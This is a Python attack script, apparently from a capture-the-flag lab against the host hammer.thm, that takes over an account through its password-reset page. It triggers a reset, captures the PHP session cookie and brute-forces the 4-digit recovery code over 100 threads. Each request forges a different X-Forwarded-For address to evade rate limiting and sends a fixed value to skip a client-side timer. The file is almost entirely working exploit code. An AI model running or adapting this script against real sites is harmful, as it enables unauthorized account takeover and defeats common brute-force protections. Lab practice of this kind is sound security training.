import requests
import concurrent.futures
import sys
import os

# Target information
TARGET_URL = "http://hammer.thm:1337/reset_password.php"
EMAIL = "tester@hammer.thm"

# Function to get the initial session cookie
def get_initial_session_cookie():
    # Starts the password reset mechanism and
    # grabs the single session cookie that is generated.
    print("[*] Initiating password reset for target...")

    session = None
    session_cookie_id = None

    # Use a Session object to automatically track cookies
    session = requests.Session()

    try:
        # Visit the page normally to initialize the PHP session
        session.get(TARGET_URL, timeout=5)

        # Submit the form to trigger the 4-digit code generation
        data = {"email": EMAIL}
        session.post(TARGET_URL, data=data, timeout=5)

        # Extract the cookie from the session object
        session_cookie_id = session.cookies.get("PHPSESSID")

        if session_cookie_id != None:
            print(f"[+] Got valid session: {session_cookie_id}")
            return session_cookie_id
    
    except requests.RequestException as e:
        print(f"[-] Error occurred: {e}")
        sys.exit(1)

    return None

# Function to attempt a single PIN guess
def send_pin(pin, session_cookie_id):
    # Send a single brute-force attempt to the server with the given PIN and session cookie.
    formatted_pin = f"{pin:04d}"

    # Spoof the IP address to bypass rate limiting
    headers = {
        "X-Forwarded-For": f"10.10.10.{pin}",
        "Content-Type": "application/x-www-form-urlencoded"
    }

    data = {
        "recovery_code": formatted_pin,
        "s": "172" # Client-side timer bypass
    }

    cookies = {
        "PHPSESSID": session_cookie_id
    }

    try:
        response = requests.post(TARGET_URL, headers=headers, data=data, cookies=cookies, timeout=5)

        # Check if the "Invalid" message is MISSING from the response
        if "Invalid or expired recovery code" not in response.text:
            print(f"[+] Found valid PIN: {formatted_pin}")
            return formatted_pin
        
        else:
            return False

    except requests.RequestException as e:
        print(f"[-] Error occurred: {e}")

    return None

def main():
    # 1. Get the single, static session ID
    session_cookie_id = get_initial_session_cookie()

    if session_cookie_id == None:
        print("[-] Failed to obtain session cookie. Exiting.")
        sys.exit(1)

    # 2. Brute-force the 4-digit PIN using concurrent threads
    print("[*] Starting brute-force attack on the 4-digit PIN...")

    with concurrent.futures.ThreadPoolExecutor(max_workers=100) as executor:
        futures = {executor.submit(send_pin, pin, session_cookie_id): pin for pin in range(10000)}

        for future in concurrent.futures.as_completed(futures):
            result = future.result()
            if result is not None and result is not False:
                print(f"\n[!!!] SUCCESS! Valid PIN found: {result}")
                print(f"[!!!] Session ID to use in browser: {session_cookie_id}")
                
                # Instantly terminates the process and kills all active threads
                os._exit(0)

    print("[-] Brute-force attack completed. No valid PIN found.")

if __name__ == "__main__":
    main()
